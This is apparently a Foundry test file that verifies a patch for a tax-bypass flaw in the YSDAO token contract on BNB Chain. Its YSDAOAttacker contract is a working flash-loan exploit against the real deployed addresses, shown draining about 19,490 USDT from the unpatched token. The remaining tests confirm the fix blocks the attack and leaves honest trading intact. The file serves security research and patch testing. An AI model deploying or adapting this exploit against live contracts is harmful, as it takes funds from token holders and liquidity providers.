// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the YSDAO (May 2026) liquidity-detection tax bypass.
//
// The fix (patch/fix.diff): _isAddLiquidity(amount) / _isRemoveLiquidity(amount) also
// require the USDT that entered / left the pair to match the transferred YSDAO amount
// at the pool's reserve ratio, as a real router add / burn does. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2026-05-YSDAO_exp --match-path test/YSDAO_patch.sol -vv

interface IERC20P {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IPairP {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function mint(address to) external returns (uint256 liquidity);
    function burn(address to) external returns (uint256 amount0, uint256 amount1);
}

interface IRouterP {
    function getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) external pure returns (uint256);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IV3PoolP {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IStakingP {
    function sync() external;
}

interface IYSDAOP {
    function tOwnedU(address) external view returns (uint256);
    function lastBuyTime(address) external view returns (uint40);
}

address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
address constant YSDAO = 0xC036A13d7A6A84677DfCCeC483eed124654B7918;
address constant STAKING = 0x3E13019dA3BAAd134493e751704D2D4245Eec7CA;
address constant PAIR = 0x24Df7bdBC67b0EB03074Ea9d8CbbA0445fB35937;
address constant V3_POOL = 0x172fcD41E0913e95784454622d1c3724f546f849;
address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

/// The DeFiHackLabs attack from test/YSDAO_exp.sol, moved into its own contract so it
/// can run against both versions. Profit stays in this contract.
contract YSDAOAttacker {
    uint256 constant FLASH_AMOUNT = 8_000_002 ether;
    uint256 constant BUY_USDT_AMOUNT = 8_000_000 ether;
    uint256 constant PAIR_CALLBACK_REPAY = 8_000_000 ether + 2;

    function run() external {
        IV3PoolP(V3_POOL).flash(address(this), FLASH_AMOUNT, 0, abi.encode(V3_POOL, FLASH_AMOUNT));
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata data) external {
        (, uint256 amount) = abi.decode(data, (address, uint256));
        require(msg.sender == V3_POOL, "invalid flash callback");

        (uint112 reserveUSDT, uint112 reserveYSDAO,) = IPairP(PAIR).getReserves();
        uint256 ysdaoOut = IRouterP(ROUTER).getAmountOut(BUY_USDT_AMOUNT, reserveUSDT, reserveYSDAO);
        IPairP(PAIR).swap(1, ysdaoOut, address(this), hex"30783031");

        IStakingP(STAKING).sync();
        IERC20P(USDT).transfer(PAIR, 1 ether);

        IERC20P(YSDAO).approve(ROUTER, type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = YSDAO;
        path[1] = USDT;
        IRouterP(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
            IERC20P(YSDAO).balanceOf(address(this)), 0, path, address(this), block.timestamp + 60
        );

        IERC20P(USDT).transfer(V3_POOL, amount + fee0);
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        require(msg.sender == PAIR, "invalid v2 callback");
        IERC20P(USDT).transfer(PAIR, PAIR_CALLBACK_REPAY);
    }
}

contract YSDAOPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc036a13d7a6a84677dfccec483eed124654b7918.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 101_088_361 - 1);
        vm.label(USDT, "USDT");
        vm.label(YSDAO, "YSDAO");
        vm.label(STAKING, "YSDAO Staking");
        vm.label(PAIR, "YSDAO/USDT Pair");
        vm.label(V3_POOL, "USDT/WBNB V3 Pool");
        vm.label(ROUTER, "Pancake Router");
    }

    function _applyPatch() internal {
        vm.etch(YSDAO, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (YSDAOAttacker a) {
        a = new YSDAOAttacker{salt: bytes32(uint256(0x75da0))}();
    }

    /// Control: the unpatched token lets the attack take ~19,490.91 USDT.
    function test_vulnerable_exploitProfits() public {
        uint256 stakingBefore = IERC20P(USDT).balanceOf(STAKING);
        YSDAOAttacker attacker = _deployAttacker();
        attacker.run();
        uint256 profit = IERC20P(USDT).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: staking USDT pushed into the pair", stakingBefore - IERC20P(USDT).balanceOf(STAKING), 18);
        assertApproxEqAbs(profit, 19_490.907296125583506343 ether, 1e12, "vulnerable YSDAO should be exploited");
    }

    /// Patched: the spoofed "removal" buy is taxed and exceeds the buy cap, so the whole attack reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint112 r0Before, uint112 r1Before,) = IPairP(PAIR).getReserves();
        uint256 pairUsdtBefore = IERC20P(USDT).balanceOf(PAIR);
        uint256 stakingBefore = IERC20P(USDT).balanceOf(STAKING);
        YSDAOAttacker attacker = _deployAttacker();

        // YSDAO's transfer reverts with "max cap buy"; the pair's _safeTransfer rethrows it as
        // "Pancake: TRANSFER_FAILED", which unwinds the swap and the flash loan.
        vm.expectRevert(bytes("Pancake: TRANSFER_FAILED"));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = IPairP(PAIR).getReserves();
        emit log_named_decimal_uint("patched: pair USDT reserve", r0After, 18);
        emit log_named_decimal_uint("patched: pair YSDAO reserve", r1After, 18);
        emit log_named_decimal_uint("patched: staking USDT", IERC20P(USDT).balanceOf(STAKING), 18);
        emit log_named_decimal_uint("patched: buy cap (reserve / 10)", uint256(r1Before) / 10, 18);
        assertEq(r0After, r0Before, "pair USDT reserve unchanged");
        assertEq(r1After, r1Before, "pair YSDAO reserve unchanged");
        assertEq(IERC20P(USDT).balanceOf(PAIR), pairUsdtBefore, "pair keeps its USDT");
        assertEq(IERC20P(USDT).balanceOf(STAKING), stakingBefore, "staking keeps its USDT");
        assertEq(IERC20P(USDT).balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    function _buy(address user, uint256 usdtIn) internal returns (uint256 got) {
        deal(USDT, user, IERC20P(USDT).balanceOf(user) + usdtIn);
        address[] memory path = new address[](2);
        path[0] = USDT;
        path[1] = YSDAO;
        uint256 before = IERC20P(YSDAO).balanceOf(user);
        vm.startPrank(user);
        IERC20P(USDT).approve(ROUTER, usdtIn);
        IRouterP(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(usdtIn, 0, path, user, block.timestamp);
        vm.stopPrank();
        got = IERC20P(YSDAO).balanceOf(user) - before;
    }

    /// The fork state (anvil_state.json) only holds the storage the attack touched: the pair's
    /// `factory` (slot 5) and LP `totalSupply` (slot 0) are missing, and the Pancake factory has
    /// no code. pair.mint/burn need both. Test scaffolding only: restore the factory address,
    /// answer feeTo() with "no protocol fee", and give the pair an LP supply of sqrt(r0 * r1).
    /// None of this touches what YSDAO's checks read (reserves and the pair's USDT balance).
    function _prepareLpState() internal {
        address factory = 0xcA143Ce32Fe78f1f7019d7d551a6402fC5350c73;
        vm.store(PAIR, bytes32(uint256(5)), bytes32(uint256(uint160(factory))));
        vm.etch(factory, hex"00");
        vm.mockCall(factory, abi.encodeWithSignature("feeTo()"), abi.encode(address(0)));
        (uint112 r0, uint112 r1,) = IPairP(PAIR).getReserves();
        vm.store(PAIR, bytes32(uint256(0)), bytes32(_sqrt(uint256(r0) * r1)));
    }

    function _sqrt(uint256 y) internal pure returns (uint256 z) {
        if (y > 3) {
            z = y;
            uint256 x = y / 2 + 1;
            while (x < z) {
                z = x;
                x = (y / x + x) / 2;
            }
        } else if (y != 0) {
            z = 1;
        }
    }

    /// Honest add, exactly as PancakeRouter.addLiquidity(USDT, YSDAO, ...) does it: USDT at the
    /// router's quote first, then the YSDAO, then mint. Must be classified as an add (3% fee only).
    function _addLiquidity(address user, uint256 ysdaoAmount) internal returns (uint256 liquidity) {
        (uint112 r0, uint112 r1,) = IPairP(PAIR).getReserves();
        uint256 usdtAmount = (ysdaoAmount * r0) / r1; // PancakeLibrary.quote(amountB, reserveB, reserveA)
        deal(USDT, user, usdtAmount);
        uint256 pairYsdaoBefore = IERC20P(YSDAO).balanceOf(PAIR);
        uint256 costBasis = IYSDAOP(YSDAO).tOwnedU(user);
        vm.startPrank(user);
        IERC20P(USDT).transfer(PAIR, usdtAmount);
        IERC20P(YSDAO).transfer(PAIR, ysdaoAmount);
        liquidity = IPairP(PAIR).mint(user);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: add USDT", usdtAmount, 18);
        emit log_named_decimal_uint("patched: add YSDAO", ysdaoAmount, 18);
        assertGt(liquidity, 0, "LP minted");
        assertEq(
            IERC20P(YSDAO).balanceOf(PAIR) - pairYsdaoBefore, ysdaoAmount - (ysdaoAmount * 300) / 10000, "add pays only the 3% fee"
        );
        assertEq(IYSDAOP(YSDAO).tOwnedU(user), costBasis, "add is not treated as a sell");
    }

    /// Honest removal, as PancakeRouter.removeLiquidity does it: LP to the pair, then burn.
    /// The pair sends USDT, then YSDAO. Must be classified as a removal (untaxed).
    function _removeLiquidity(address user, uint256 liquidity) internal {
        uint256 ysdaoBefore = IERC20P(YSDAO).balanceOf(user);
        uint40 buyTime = IYSDAOP(YSDAO).lastBuyTime(user);
        vm.startPrank(user);
        IPairP(PAIR).transfer(PAIR, liquidity);
        (uint256 usdtOut, uint256 ysdaoOut) = IPairP(PAIR).burn(user);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: remove USDT", usdtOut, 18);
        emit log_named_decimal_uint("patched: remove YSDAO", ysdaoOut, 18);
        assertGt(ysdaoOut, 0, "YSDAO returned");
        assertEq(IERC20P(YSDAO).balanceOf(user) - ysdaoBefore, ysdaoOut, "removal is untaxed");
        assertEq(IYSDAOP(YSDAO).lastBuyTime(user), buyTime, "removal is not a buy");
    }

    /// The patch keeps the honest flows: a router buy is taxed and recorded, an add (USDT first, at
    /// the router quote) pays only the 3% add fee, and a removal is an untaxed transfer.
    function test_patched_buyAddRemoveLiquidityStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");

        uint256 got = _buy(alice, 1_000 ether);
        emit log_named_decimal_uint("patched: alice bought YSDAO", got, 18);
        assertGt(got, 0, "alice bought YSDAO");
        assertGt(IYSDAOP(YSDAO).tOwnedU(alice), 0, "buy records the USDT cost basis");
        assertEq(IYSDAOP(YSDAO).lastBuyTime(alice), uint40(block.timestamp), "buy records the buy time");

        _prepareLpState();
        uint256 liquidity = _addLiquidity(alice, got);
        vm.warp(block.timestamp + 1 hours);
        _removeLiquidity(alice, liquidity);
    }

    /// The add-side spoof: 1 USDT sent to the pair no longer turns a sale into an "add".
    function test_patched_oneUsdtDonationNoLongerSkipsSellChecks() public {
        _applyPatch();
        address bob = makeAddr("bob");
        uint256 got = _buy(bob, 1_000 ether);
        deal(USDT, bob, 1 ether);
        vm.startPrank(bob);
        IERC20P(USDT).transfer(PAIR, 1 ether);
        // Within the cooldown: the sell path's "cold" check now applies.
        vm.expectRevert(bytes("cold"));
        IERC20P(YSDAO).transfer(PAIR, got);
        vm.stopPrank();
    }

    /// Control for the add-side spoof: on the original code the same transfer is booked as an add (3% fee only).
    function test_vulnerable_oneUsdtDonationSkipsSellChecks() public {
        address bob = makeAddr("bob");
        uint256 got = _buy(bob, 1_000 ether);
        deal(USDT, bob, 1 ether);
        uint256 pairBefore = IERC20P(YSDAO).balanceOf(PAIR);
        vm.startPrank(bob);
        IERC20P(USDT).transfer(PAIR, 1 ether);
        IERC20P(YSDAO).transfer(PAIR, got); // no "cold" revert, no profit tax
        vm.stopPrank();
        assertEq(IERC20P(YSDAO).balanceOf(PAIR) - pairBefore, got - (got * 300) / 10000, "only the 3% add fee");
    }
}
